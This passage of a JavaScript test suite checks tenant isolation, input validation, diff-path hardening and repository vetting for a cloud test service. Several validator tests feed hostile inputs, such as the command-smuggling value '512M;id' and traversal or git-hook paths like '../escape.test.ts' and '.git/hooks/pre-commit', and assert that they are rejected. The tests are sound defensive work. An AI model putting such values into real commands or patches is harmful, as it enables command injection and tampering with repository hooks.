      assert.equal(nodesOpJson.nodes[0].ownerKey, "op:operator-1");

      // [R2-CLI-02] GET /v1/jobs on publicApp returns ONLY own jobs, respects status=running & limit
      await storage.createJob({
        id: "j-a-1",
        kind: "test",
        spec: "a.spock",
        user: "tenant-a",
        shardsRequested: 1,
      });
      await storage.createJob({
        id: "j-a-2",
        kind: "test",
        spec: "a2.spock",
        user: "tenant-a",
        shardsRequested: 1,
      });
      await storage.finishJob("j-a-2", { status: "passed", shardsCompleted: 1 });
      await storage.createJob({
        id: "j-b-1",
        kind: "test",
        spec: "b.spock",
        user: "tenant-b",
        shardsRequested: 1,
      });

      const jobsAllA = await (
        await mod.publicApp.fetch(
          new Request("https://spock.cloud/v1/jobs", {
            headers: { authorization: `Bearer ${tokA}` },
          }),
          env,
          fakeExecCtx,
        )
      ).json();
      assert.equal(jobsAllA.jobs.length, 2);
      assert.ok(jobsAllA.jobs.every((j) => j.user === "tenant-a"));

      const jobsRunA = await (
        await mod.publicApp.fetch(
          new Request("https://spock.cloud/v1/jobs?status=running&limit=1", {
            headers: { authorization: `Bearer ${tokA}` },
          }),
          env,
          fakeExecCtx,
        )
      ).json();
      assert.equal(jobsRunA.jobs.length, 1);
      assert.equal(jobsRunA.jobs[0].id, "j-a-1");

      // [R2-CLI-03] GET /v1/findings?status=... filters exact visible status & blocks hidden statuses
      for (const [id, status] of [
        ["f-ver", "verified"],
        ["f-pr", "pr_opened"],
        ["f-pend", "pending_verify"],
      ]) {
        await storage.createFinding(
          {
            id,
            repo: "org/repo-a",
            baseSha: "a".repeat(40),
            bugSlug: id,
            title: id,
            severity: "high",
            ecosystem: "rust",
            visibility: "private",
            status,
            dedupKey: `dk-${id}`,
            reproCmd: "cargo test",
            reproFiles: ["tests/a.rs"],
            fixFiles: ["src/a.rs"],
            r2Prefix: `findings/${id}`,
            hasBundle: false,
            user: "tenant-a",
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          { force: true },
        );
      }
      const fVerRes = await (
        await mod.publicApp.fetch(
          new Request("https://spock.cloud/v1/findings?status=verified", {
            headers: { authorization: `Bearer ${tokA}` },
          }),
          env,
          fakeExecCtx,
        )
      ).json();
      assert.deepEqual(
        fVerRes.findings.map((f) => f.id),
        ["f-ver"],
      );
      const fHiddenRes = await (
        await mod.publicApp.fetch(
          new Request("https://spock.cloud/v1/findings?status=pending_verify", {
            headers: { authorization: `Bearer ${tokA}` },
          }),
          env,
          fakeExecCtx,
        )
      ).json();
      assert.deepEqual(fHiddenRes.findings, []);

      // [R2-CLI-04 & R2-BE-09] POST /v1/findings strips verify_now & force, and checks campaign_id repo ownership
      const repoTarBytes = new Uint8Array([1, 2, 3, 4]);
      const repoTarHash = await sha256Hex(repoTarBytes);
      await storage.putArtifact(repoTarHash, "repo-tar", "repo.tar.gz", repoTarBytes);
      await storage.createCampaign({
        id: "camp-other-tenant",
        repo: "org/repo-b",
        baseSha: "b".repeat(40),
        visibility: "private",
        status: "running",
        budgetUsd: 5,
        spentUsd: 0,
        durationMs: 60_000,
        user: "tenant-b",
        createdAt: Date.now(),
        updatedAt: Date.now(),
      });
      const crossCampRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/findings", {
          method: "POST",
          headers: {
            authorization: `Bearer ${tokA}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({
            repo: "org/repo-a",
            base_sha: "a".repeat(40),
            bug_slug: "bug-cross",
            title: "Cross campaign",
            campaign_id: "camp-other-tenant",
            repro_patch: VALID_REPRO_PATCH,
            fix_patch: VALID_FIX_PATCH,
            repro_cmd: "cargo test --test repro_bug",
          }),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(crossCampRes.status, 404);

      const postFindingPayload = {
        repo: "org/repo-a",
        base_sha: "a".repeat(40),
        bug_slug: "bug-verify-strip",
        title: "Verify strip test",
        visibility: "public",
        verify_now: true,
        force: true,
        repo_artifact_hash: repoTarHash,
        repro_patch: VALID_REPRO_PATCH,
        fix_patch: VALID_FIX_PATCH,
        repro_cmd: "cargo test --test repro_bug",
      };
      const pf1 = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/findings", {
          method: "POST",
          headers: {
            authorization: `Bearer ${tokA}`,
            "content-type": "application/json",
          },
          body: JSON.stringify(postFindingPayload),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(pf1.status, 201);
      const pf1Json = await pf1.json();
      assert.equal(verifierCalled, false, "non-admin POST /v1/findings must NEVER trigger VerifierSandbox");
      assert.equal(pf1Json.finding.visibility, "private");
      assert.equal(pf1Json.finding.status, "pending_verify");

      // Repeating with force: true must still deduplicate because force is stripped to false
      const pf2 = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/findings", {
          method: "POST",
          headers: {
            authorization: `Bearer ${tokA}`,
            "content-type": "application/json",
          },
          body: JSON.stringify(postFindingPayload),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(pf2.status, 200);
      assert.equal((await pf2.json()).deduplicated, true);

      // [R2-CLI-05] Tenant-scoped wasi-state snapshot IDs & sanitized cwasm cache hits
      const identicalBytes = new Uint8Array([42, 43, 44, 45]);
      const snapARes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/snapshots", {
          method: "POST",
          headers: {
            authorization: `Bearer ${tokA}`,
            "content-type": "application/octet-stream",
            "x-spock-snapshot-kind": "wasi-state",
            "x-spock-label": "a-snap",
          },
          body: identicalBytes,
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(snapARes.status, 200);
      const snapA = (await snapARes.json()).snapshot;

      const snapBRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/snapshots", {
          method: "POST",
          headers: {
            authorization: `Bearer ${tokB}`,
            "content-type": "application/octet-stream",
            "x-spock-snapshot-kind": "wasi-state",
            "x-spock-label": "b-snap",
          },
          body: identicalBytes,
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(snapBRes.status, 200);
      const snapB = (await snapBRes.json()).snapshot;

      assert.notEqual(snapA.id, snapB.id, "identical wasi-state bytes from different tenants must get distinct snapshot IDs");
      assert.equal((await storage.getSnapshotMeta(snapA.id))?.user, "tenant-a");
      assert.equal((await storage.getSnapshotMeta(snapB.id))?.user, "tenant-b");

      // cwasm cache hit for Tenant B must NOT leak Tenant A's user/label/createdAt or overwrite Tenant A's record
      const sharedWasmBytes = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
      const sharedWasmHash = await sha256Hex(sharedWasmBytes);
      await storage.putArtifact(sharedWasmHash, "wasm", "shared.wasm", sharedWasmBytes);
      await storage.saveSnapshotMeta({
        id: `cwasm-${sharedWasmHash.slice(0, 32)}`,
        kind: "cwasm",
        wasmHash: sharedWasmHash,
        r2Key: `snapshots/cwasm-${sharedWasmHash.slice(0, 32)}`,
        size: 128,
        label: "tenant-a-private-label",
        user: "tenant-a",
        createdAt: 12345,
      });
      const cwasmHitRes = await mod.publicApp.fetch(
        new Request("https://spock.cloud/v1/snapshots", {
          method: "POST",
          headers: {
            authorization: `Bearer ${tokB}`,
            "content-type": "application/json",
          },
          body: JSON.stringify({ kind: "cwasm", wasm_hash: sharedWasmHash }),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(cwasmHitRes.status, 200);
      const cwasmHitJson = await cwasmHitRes.json();
      assert.equal(cwasmHitJson.cached, true);
      assert.equal(cwasmHitJson.snapshot.user, "tenant-b");
      assert.equal(cwasmHitJson.snapshot.label, undefined);
      assert.notEqual(cwasmHitJson.snapshot.createdAt, 12345);
      // Tenant A's stored metadata remains untouched
      const storedCwasm = await storage.getSnapshotMeta(`cwasm-${sharedWasmHash.slice(0, 32)}`);
      assert.equal(storedCwasm?.user, "tenant-a");
      assert.equal(storedCwasm?.label, "tenant-a-private-label");
    });
  });

  // ===========================================================================
  // Round-3 Bridge, Protocol, Deploy & Worker Regressions (R3-BRG-01/03/04/08/09/13/14)
  // ===========================================================================
  describe("Round-3 Cloud Bridge, Protocol, Deploy & Worker Regressions (R3-BRG-*)", () => {
  it("R3-BRG-01: fails closed when a shard errors before any seed runs (failed_seed === null && actual === 'error')", () => {
    const baseResult = {
      spec: "spec/a.spock",
      name: "t1",
      model: "M",
      runtime: "exec",
      entry: "bin/sut",
      mode: "dst",
      passed: true,
      expected: "ok",
      actual: "ok",
      seeds_run: 5,
      failed_seed: null,
      seconds: 0.1,
      seeds_per_sec: 50,
      actions_covered: 2,
      actions_total: 2,
      fields_covered: 1,
      fields_total: 1,
      missing_actions: [],
      missing_fields: [],
    };
    const errResult = {
      ...baseResult,
      passed: false,
      actual: "error",
      seeds_run: 0,
      failed_seed: null,
      actions_covered: 0,
      actions_total: 0,
      fields_covered: 0,
      fields_total: 0,
      detail: "permission denied spawning sut",
    };

    assert.equal(isSemanticFailure(baseResult), false);
    assert.equal(isSemanticFailure({ ...baseResult, actual: "coverage" }), false);
    assert.equal(isSemanticFailure(errResult), true);

    const req = {
      files: [{ path: "spec/a.spock", hash: "a".repeat(64) }],
      spec: "spec/a.spock",
      test_name: "t1",
      seed_start: 0,
      seed_end: 10,
      expect: "ok",
      coverage: "strict",
    };

    // Mixed ok shard + pre-seed error shard must NEVER silently return passed: true
    const agg = aggregateTestShards(
      req,
      [
        { result: baseResult, seed_start: 0, seed_end: 5, elapsed_ms: 10, runner_id: "r0", exit_code: 0 },
        { result: errResult, seed_start: 5, seed_end: 10, elapsed_ms: 5, runner_id: "r1", exit_code: 1 },
      ],
      2,
      false,
      15,
    );
    assert.equal(agg.result.passed, false);
    assert.equal(agg.result.actual, "error");
    assert.equal(agg.result.failed_seed, null);
    assert.equal(agg.result.detail, "permission denied spawning sut");
    assert.equal(agg.result.replay, undefined);
    assert.equal(agg.result.actions_total, 2);
    assert.equal(agg.result.actions_covered, 2);

    // Concrete failed_seed sorts deterministically ahead of failed_seed === null error shard
    const seedFailResult = {
      ...baseResult,
      passed: false,
      actual: "diverges",
      seeds_run: 3,
      failed_seed: 2,
      detail: "state mismatch at step 4",
    };
    const aggWithConcrete = aggregateTestShards(
      req,
      [
        { result: errResult, seed_start: 5, seed_end: 10, elapsed_ms: 5, runner_id: "r1", exit_code: 1 },
        { result: seedFailResult, seed_start: 0, seed_end: 5, elapsed_ms: 8, runner_id: "r0", exit_code: 1 },
      ],
      2,
      true,
      12,
    );
    assert.equal(aggWithConcrete.result.passed, false);
    assert.equal(aggWithConcrete.result.actual, "diverges");
    assert.equal(aggWithConcrete.result.failed_seed, 2);
  });

  it("R3-BRG-03, R3-BRG-04, R3-BRG-13: static _headers, /mcp/* runWorkerFirst, non-container bindings under NO_CONTAINERS, parameterized container names, 0.18.0 bump", () => {
    const cloudRoot = resolve(import.meta.dirname, "..");

    // R3-BRG-03: cloud/public/_headers
    const headersPath = join(cloudRoot, "public", "_headers");
    assert.equal(existsSync(headersPath), true, "cloud/public/_headers must exist");
    const headersText = readFileSync(headersPath, "utf8");
    assert.match(headersText, /^\/\*\s*$/m);
    assert.match(headersText, /X-Frame-Options:\s*DENY/);
    assert.match(headersText, /Content-Security-Policy:\s*frame-ancestors 'none'/);
    assert.match(headersText, /X-Content-Type-Options:\s*nosniff/);
    assert.match(headersText, /Referrer-Policy:\s*strict-origin-when-cross-origin/);

    // R3-BRG-03 / 04 / 13: cloud/cloudflare.config.ts
    const cfConfig = readFileSync(join(cloudRoot, "cloudflare.config.ts"), "utf8");
    assert.match(cfConfig, /"\/mcp\/\*"/, "runWorkerFirst must include /mcp/*");
    assert.match(cfConfig, /import\s+pkg\s+from\s+"\.\/package\.json"\s+with\s+\{\s*type:\s*"json"\s*\}/);
    assert.match(cfConfig, /SPOCK_CLOUD_VERSION:\s*bindings\.text\(pkg\.version\)/);
    assert.match(cfConfig, /SPOCK_RUNNER_CONTAINER_NAME/);
    assert.match(cfConfig, /SPOCK_VERIFIER_CONTAINER_NAME/);
    assert.match(cfConfig, /WORKER_NAME === "spock-cloud" \? "spock-runner" : `\$\{WORKER_NAME\}-runner`/);
    assert.match(cfConfig, /WORKER_NAME === "spock-cloud" \? "spock-verifier" : `\$\{WORKER_NAME\}-verifier`/);

    // Non-container bindings/exports must NOT be gated behind !NO_CONTAINERS
    assert.doesNotMatch(cfConfig, /\.\.\.\(!NO_CONTAINERS\s*\?\s*\{\s*LOADER:/);
    assert.match(cfConfig, /\n\s*LOADER:\s*bindings\.workerLoader\(\),/);
    // Extract the !NO_CONTAINERS env block and ensure only SPOCK_RUNNER & VERIFIER_SANDBOX live inside it
    const noContainerEnvMatch = /\.\.\.\(!NO_CONTAINERS\s*\?\s*\{([\s\S]*?)\}\s*:\s*\{\}\)/.exec(cfConfig);
    assert.ok(noContainerEnvMatch, "expected !NO_CONTAINERS env gate for containers");
    assert.match(noContainerEnvMatch[1], /SPOCK_RUNNER:/);
    assert.match(noContainerEnvMatch[1], /VERIFIER_SANDBOX:/);
    assert.doesNotMatch(noContainerEnvMatch[1], /JOB_COORDINATOR|CAMPAIGN_AGENT|EVENT_HUB|LOADER/);
    // Ensure exports block keeps SpockJobCoordinator, CampaignAgent, EventHub unconditional
    const exportsIdx = cfConfig.indexOf("exports: {");
    assert.ok(exportsIdx > 0);
    const exportsSection = cfConfig.slice(exportsIdx);
    assert.doesNotMatch(exportsSection, /!NO_CONTAINERS/);
    assert.match(exportsSection, /SpockJobCoordinator:\s*exports\.durableObject\(\{\s*storage:\s*"sqlite"\s*\}\)/);
    assert.match(exportsSection, /CampaignAgent:\s*exports\.durableObject\(\{\s*storage:\s*"sqlite"\s*\}\)/);
    assert.match(exportsSection, /EventHub:\s*exports\.durableObject\(\{\s*storage:\s*"sqlite"\s*\}\)/);

    // R3-BRG-13: cloud/package.json, package-lock.json, and the workspace crates stay in lockstep with workspace Cargo.toml
    const repoRoot = resolve(cloudRoot, "..");
    const rootCargo = readFileSync(join(repoRoot, "Cargo.toml"), "utf8");
    const wsVersionMatch = /\[workspace\.package\][\s\S]*?^version\s*=\s*"([^"]+)"/m.exec(rootCargo);
    assert.ok(wsVersionMatch, "expected [workspace.package] version in Cargo.toml");
    const workspaceVersion = wsVersionMatch[1];
    const pkg = JSON.parse(readFileSync(join(cloudRoot, "package.json"), "utf8"));
    assert.equal(pkg.version, workspaceVersion);
    const pkgLock = JSON.parse(readFileSync(join(cloudRoot, "package-lock.json"), "utf8"));
    assert.equal(pkgLock.version, workspaceVersion);
    assert.equal(pkgLock.packages[""].version, workspaceVersion);
    const dstCargo = readFileSync(join(repoRoot, "crates", "spock_dst_wasm", "Cargo.toml"), "utf8");
    assert.match(dstCargo, /^name = "spock_dst_wasm"$/m);
    assert.match(dstCargo, /^version\.workspace = true$/m);
    const dstLock = readFileSync(join(repoRoot, "Cargo.lock"), "utf8");
    assert.match(dstLock, new RegExp(`^name = "spock_dst_wasm"\nversion = "${workspaceVersion.replace(/\./g, "\\.")}"$`, "m"));
  });

  it("R3-BRG-08, R3-BRG-09, R3-BRG-14: worker entry_bins Tier-1 bypass guard, auto_symmetry/max_memory validation & forwarding, unsafe seed integer rejection", async () => {
    // Protocol max_memory validator
    for (const good of ["512M", "2GiB", "1024B", "4G", "64KiB", "1048576", "1T"]) {
      assert.equal(isValidMaxMemory(good), true, `expected valid max_memory: ${good}`);
    }
    for (const bad of ["", "--evil", "512M;id", "1234567890G", "1.5G", "-10M", "512 M", 512, null]) {
      assert.equal(isValidMaxMemory(bad), false, `expected invalid max_memory: ${String(bad)}`);
    }

    await withWorkerModule(async (mod) => {
      const { tables, storage } = makeStorageTables();
      const specSrc = `
model M { init = S::init; next = S::next; }
test t {
  model = M;
  mode = dst;
  runtime = wasm;
  entry = "app.wasm";
}
`;
      const specBytes = new TextEncoder().encode(specSrc);
      const specHash = await sha256Hex(specBytes);
      const wasmBytes = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
      const wasmHash = await sha256Hex(wasmBytes);
      await storage.putArtifact(specHash, "spock", "spec.spock", specBytes);
      await storage.putArtifact(wasmHash, "wasm", "app.wasm", wasmBytes);

      let coordStartPayload = null;
      let runnerCheckPayload = null;
      const env = {
        __tables: tables,
        LOADER: { get() { throw new Error("Tier-1 LOADER must not be invoked"); } },
        ASSETS: { async fetch() { return new Response("", { status: 404 }); } },
        JOB_COORDINATOR: {
          getByName() {
            return {
              async fetch(_url, init) {
                coordStartPayload = JSON.parse(String(init?.body ?? "{}"));
                return Response.json({ ok: true });
              },
            };
          },
        },
        SPOCK_RUNNER: {
          getByName() {
            return {
              async fetch(_url, init) {
                runnerCheckPayload = JSON.parse(String(init?.body ?? "{}"));
                return Response.json({
                  exit_code: 0,
                  stdout: "ok\n",
                  stderr: "",
                  elapsed_ms: 5,
                  runner_id: "mock-runner",
                });
              },
            };
          },
        },
      };

      // R3-BRG-08: POST /v1/test with entry_bins skips Tier-1 even for core WASI P1 Wasm
      const ebRes = await mod.app.fetch(
        new Request("http://127.0.0.1/v1/test", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [
              { path: "spec.spock", hash: specHash },
              { path: "app.wasm", hash: wasmHash },
            ],
            spec: "spec.spock",
            test_name: "t",
            seed_start: 0,
            seed_end: 5,
            entry_bins: ["app=app.wasm"],
          }),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(ebRes.status, 200);
      assert.equal(coordStartPayload.tier1, undefined, "entry_bins must skip Tier-1");
      assert.match(String(coordStartPayload.tier1SkipReason), /entry_bins requires Tier-2/);

      // R3-BRG-14: POST /v1/test rejects unsafe integer seeds and negative seeds with HTTP 400
      for (const [s0, s1] of [
        [9007199254740992, 9007199254740994],
        [Number.MAX_SAFE_INTEGER, Number.MAX_SAFE_INTEGER + 1],
        [1e20, 1e20 + 100000],
        [-1, 5],
      ]) {
        const badSeedRes = await mod.app.fetch(
          new Request("http://127.0.0.1/v1/test", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({
              files: [{ path: "spec.spock", hash: specHash }],
              spec: "spec.spock",
              test_name: "t",
              seed_start: s0,
              seed_end: s1,
            }),
          }),
          env,
          fakeExecCtx,
        );
        assert.equal(badSeedRes.status, 400, `expected 400 for seed range [${s0}, ${s1})`);
      }

      // R3-BRG-09: POST /v1/check rejects invalid max_memory and non-boolean auto_symmetry (400)
      const badMemRes = await mod.app.fetch(
        new Request("http://127.0.0.1/v1/check", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
            max_memory: "--evil",
          }),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(badMemRes.status, 400);

      const badSymRes = await mod.app.fetch(
        new Request("http://127.0.0.1/v1/check", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
            auto_symmetry: "yes",
          }),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(badSymRes.status, 400);

      // R3-BRG-09: POST /v1/check with auto_symmetry: true & max_memory: "512M" skips Tier-1 and forwards both
      const okCheckRes = await mod.app.fetch(
        new Request("http://127.0.0.1/v1/check", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
            auto_symmetry: true,
            max_memory: "512M",
          }),
        }),
        env,
        fakeExecCtx,
      );
      assert.equal(okCheckRes.status, 200);
      assert.equal(runnerCheckPayload.auto_symmetry, true);
      assert.equal(runnerCheckPayload.max_memory, "512M");
    });
  });
  });

  describe("Round-4 Control-Plane, DO, Storage CAS, Vetting, GitHub App & Wire regressions (R4-*)", () => {
  it("R4-A-01 & R4-D-07: PrShepherdCore arms stale-lock recovery alarm when locked in fixing and survives transient onStateChange errors", async () => {
    const { PrShepherdCore, SHEPHERD_FIXING_STALE_MS } = await import("../src/pr_shepherd.ts");
    const mem = new Map();
    const alarms = [];
    let clock = 100_000;
    let throwMirror = true;

    const shepherd = new PrShepherdCore({
      storage: {
        get: async (k) => mem.get(k),
        put: async (k, v) => {
          mem.set(k, v);
        },
        setAlarm: async (t) => {
          alarms.push(t);
        },
        deleteAlarm: async () => {
          alarms.push(null);
        },
      },
      now: () => clock,
      fetchFeedback: async () => ({
        repo: "acme/repo",
        prNumber: 7,
        prState: "open",
        merged: false,
        headSha: "abc1234",
        reviews: [],
        reviewComments: [],
        issueComments: [],
        checkRuns: [],
      }),
      proposeAndVerifyFollowup: async () => ({ action: "escalate", reason: "noop" }),
      pushCommit: async () => ({ commitSha: "def5678" }),
      reply: async () => undefined,
      onStateChange: async () => {
        if (throwMirror) throw new Error("KeystoneDB transient 503");
      },
    });

    // [R4-D-07] start() must still schedule its alarm even if onStateChange throws.
    const started = await shepherd.start({
      findingId: "f-r4-1",
      repo: "acme/repo",
      prNumber: 7,
      branchName: "spock/fix-1",
      headSha: "abc1234",
    });
    assert.equal(started.status, "watching");
    assert.equal(alarms.length, 1, "start() must still schedule alarm despite onStateChange error");
    assert.ok(typeof alarms[0] === "number" && alarms[0] > clock);

    // [R4-A-01] Simulate DO crash while locked in status === "fixing" with lockAge < SHEPHERD_FIXING_STALE_MS.
    throwMirror = false;
    mem.set("state", {
      ...started,
      status: "fixing",
      fixingStartedAt: 100_000,
      updatedAt: 100_000,
    });
    clock = 115_000; // 15s < 5m stale threshold
    alarms.length = 0;
    const locked = await shepherd.step("webhook:issue_comment");
    assert.equal(locked.status, "fixing");
    assert.equal(alarms.length, 1, "must arm recovery alarm before returning while fixing lock is fresh");
    assert.equal(alarms[0], 100_000 + SHEPHERD_FIXING_STALE_MS + 1_000);
  });

  it("R4-A-02 & R4-A-06: CampaignAgentCore preserves pausedDurationMs, always arms alarm when running, and checkpoints LLM spend before tool execution", async () => {
    const { CampaignAgentCore } = await import("../src/campaign_agent.ts");
    const mem = new Map();
    const alarmEvents = [];
    let clock = 1_000_000;
    let stateObservedInsideTool = null;

    const core = new CampaignAgentCore(
      {
        get: async (k) => mem.get(k),
        put: async (k, v) => {
          mem.set(k, v);
        },
        setAlarm: async (t) => {
          alarmEvents.push({ type: "set", t });
        },
        deleteAlarm: async () => {
          alarmEvents.push({ type: "delete" });
        },
      },
      {
        run: async () => {
          // [R4-A-02] Simulate a concurrent pause+resume bumping persisted pausedDurationMs mid-AI call.
          const cur = mem.get("state");
          mem.set("state", { ...cur, pausedDurationMs: 42_000, status: "running" });
          return {
            response: "Checking file before testing.",
            tool_calls: [
              {
                id: "tc-1",
                name: "read_file",
                arguments: { path: "src/lib.rs" },
              },
            ],
            usage: { prompt_tokens: 1200, completion_tokens: 300 },
          };
        },
      },
      {
        explore: async () => {
          // [R4-A-06] Inspect persisted state BEFORE tool finishes to verify pre-tool spend checkpoint.
          stateObservedInsideTool = structuredClone(mem.get("state"));
          return { ok: true, exit_code: 0, stdout: "fn main() {}", stderr: "", duration_ms: 5 };
        },
        submitAndVerifyFinding: async () => ({
          findingId: "f-unused",
          verified: false,
          status: "rejected",
          verifierLogTail: "",
        }),
        syncCampaignRecord: async () => undefined,
      },
      () => clock,
    );

    await core.start({
      campaignId: "camp-r4-a02",
      repo: "acme/widget",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "b".repeat(64),
      budgetUsd: 5,
      durationMs: 600_000,
    });
    alarmEvents.length = 0;

    const afterStep = await core.step();
    assert.ok(stateObservedInsideTool, "tool must have run");
    assert.equal(stateObservedInsideTool.iteration, 1, "R4-A-06: iteration checkpointed before tool loop");
    assert.equal(stateObservedInsideTool.inputTokens, 1200, "R4-A-06: inputTokens checkpointed before tool loop");
    assert.equal(stateObservedInsideTool.outputTokens, 300, "R4-A-06: outputTokens checkpointed before tool loop");
    assert.ok(stateObservedInsideTool.spentUsd > 0, "R4-A-06: spentUsd checkpointed before tool loop");
    assert.equal(afterStep.pausedDurationMs, 42_000, "R4-A-02: pausedDurationMs merged instead of overwritten");
    assert.equal(afterStep.status, "running");
    assert.ok(
      alarmEvents.length > 0 && alarmEvents[alarmEvents.length - 1].type === "set",
      "R4-A-02: running state must always end with setAlarm",
    );

    // Directly exercise commitTurnState with scheduleAlarmAt = null while status === "running".
    alarmEvents.length = 0;
    await core.commitTurnState({ ...afterStep, pausedDurationMs: 0 }, null);
    assert.equal(mem.get("state").pausedDurationMs, 42_000, "R4-A-02: commitTurnState merges pausedDurationMs");
    assert.equal(alarmEvents.length, 1);
    assert.equal(alarmEvents[0].type, "set", "R4-A-02: running status must NEVER deleteAlarm");
  });

  it("R4-A-08, R4-A-09 & R4-D-01: hardened diff path & workflow checks, null/non-string optional cmds, fail-closed vetting truncation & non-404 errors", async () => {
    const { parseUnifiedDiff, validateTwoCommitPatches } = await import("../src/verifier.ts");
    const { isWorkflowPath, vetPublicGithubRepo } = await import("../src/repo_vetting.ts");

    // [R4-A-08] normalizeDiffPath rejects backslashes, trailing /, empty segments, `.`, `..`, `.git`
    for (const badPath of [
      "tests\\evil.test.ts",
      "tests/dir/",
      "tests//double.test.ts",
      "./tests/dot.test.ts",
      "tests/./dot.test.ts",
      "../escape.test.ts",
      ".git/hooks/pre-commit",
      ".GIT/config",
    ]) {
      const diff = `diff --git a/${badPath} b/${badPath}\n--- a/${badPath}\n+++ b/${badPath}\n@@ -0,0 +1 @@\n+x\n`;
      const parsed = parseUnifiedDiff(diff);
      assert.ok(parsed.invalidPath, `expected invalidPath for ${badPath}`);
    }

    // [R4-A-08] isWorkflowPath normalizes `.`, `//`, `\\`, and `..`
    assert.equal(isWorkflowPath(".github/workflows/ci.yml"), true);
    assert.equal(isWorkflowPath(".github\\workflows\\ci.yml"), true);
    assert.equal(isWorkflowPath(".github//workflows/ci.yml"), true);
    assert.equal(isWorkflowPath("./.github/./workflows//deploy.yml"), true);
    assert.equal(isWorkflowPath("src/../.github/workflows/ci.yml"), true);
    assert.equal(isWorkflowPath("src/.github/workflows/ci.yml"), false);

    // [R4-D-01] validateTwoCommitPatches treats null as absent and rejects non-strings cleanly
    const goodRepro =
      "diff --git a/tests/repro.test.ts b/tests/repro.test.ts\n--- /dev/null\n+++ b/tests/repro.test.ts\n@@ -0,0 +1 @@\n+assert(true);\n";
    const goodFix =
      "diff --git a/src/app.ts b/src/app.ts\n--- a/src/app.ts\n+++ b/src/app.ts\n@@ -1 +1 @@\n-a\n+b\n";
    const withNulls = validateTwoCommitPatches(goodRepro, goodFix, "npm test", null, null, null);
    assert.equal(withNulls.ok, true, "null optional commands must be treated as absent");
    assert.equal(validateTwoCommitPatches(goodRepro, goodFix, "npm test", 123).ok, false);
    assert.equal(validateTwoCommitPatches(goodRepro, goodFix, "npm test", undefined, {}).ok, false);
    assert.equal(validateTwoCommitPatches(goodRepro, goodFix, "npm test", undefined, undefined, []).ok, false);

    // [R4-A-09] Fail closed on truncated non-package.json build file (e.g. build.rs > 128KiB)
    const oversizedBuildRs = "// comment\n".repeat(20_000);
    const truncRes = await vetPublicGithubRepo("acme/oversized", "a".repeat(40), {
      fetchImpl: async (url) => {
        const u = String(url);
        if (u === "https://api.github.com/repos/acme/oversized") {
          return Response.json({ default_branch: "main", stargazers_count: 50 });
        }
        if (u.includes("/contents?ref=")) {
          return Response.json([{ name: "build.rs", type: "file" }]);
        }
        if (u.includes("/contents/build.rs?")) {
          return new Response(oversizedBuildRs, { status: 200 });
        }
        return new Response("not found", { status: 404 });
      },
    });
    assert.equal(truncRes.safe, false, "truncated build.rs must fail closed");
    assert.equal(truncRes.riskLevel, "high");
    assert.ok(truncRes.flags.some((f) => f.severity === "high" && f.file === "build.rs"));

    // [R4-A-09] Fail closed on non-404 error/timeout for file present in rootNames or .cargo/config.toml when .cargo exists
    const errRes = await vetPublicGithubRepo("acme/flaky", "a".repeat(40), {
      fetchImpl: async (url) => {
        const u = String(url);
        if (u === "https://api.github.com/repos/acme/flaky") {
          return Response.json({ default_branch: "main", stargazers_count: 50 });
        }
        if (u.includes("/contents?ref=")) {
          return Response.json([
            { name: "Makefile", type: "file" },
            { name: ".cargo", type: "dir" },
          ]);
        }
        if (u.includes("/contents/Makefile?")) {
          return new Response("gateway error", { status: 502 });
        }
        if (u.includes("/contents/.cargo/config.toml?")) {
          throw new Error("timeout");
        }
        return new Response("not found", { status: 404 });
      },
    });
    assert.equal(errRes.safe, false, "non-404 fetch failure on present build files must fail closed");
    assert.ok(errRes.flags.some((f) => f.severity === "high" && f.file === "Makefile"));
    assert.ok(errRes.flags.some((f) => f.severity === "high" && f.file === ".cargo/config.toml"));

    // 404 on .cargo/config.toml when .cargo exists is legitimately absent (safe: true).
    const absentCargoCfg = await vetPublicGithubRepo("acme/clean-cargo", "a".repeat(40), {
      fetchImpl: async (url) => {
        const u = String(url);
        if (u === "https://api.github.com/repos/acme/clean-cargo") {
          return Response.json({ default_branch: "main", stargazers_count: 50 });
        }
        if (u.includes("/contents?ref=")) {
          return Response.json([{ name: ".cargo", type: "dir" }]);
        }
        return new Response("not found", { status: 404 });
      },
    });
    assert.equal(absentCargoCfg.safe, true);
  });

  it("R4-A-13: NodeHub prefixes node tags as node:<id> and fails pending RPCs on duplicate node replacement", async () => {
    class FakeWS {
      constructor() {
        this.attachment = null;
        this.closedWith = null;
        this.sent = [];
        this.waiters = [];
      }
      serializeAttachment(v) { this.attachment = structuredClone(v); }
      deserializeAttachment() { return this.attachment ? structuredClone(this.attachment) : null; }
      send(msg) {
        this.sent.push(msg);
        const w = this.waiters.shift();
        if (w) w(msg);
      }
      nextSent() {
        return new Promise((resolve) => this.waiters.push(resolve));
      }
      close(code = 1000, reason = "") {
        this.closedWith = { code, reason };
      }
    }
    const origWSP = globalThis.WebSocketPair;
    const origResp = globalThis.Response;
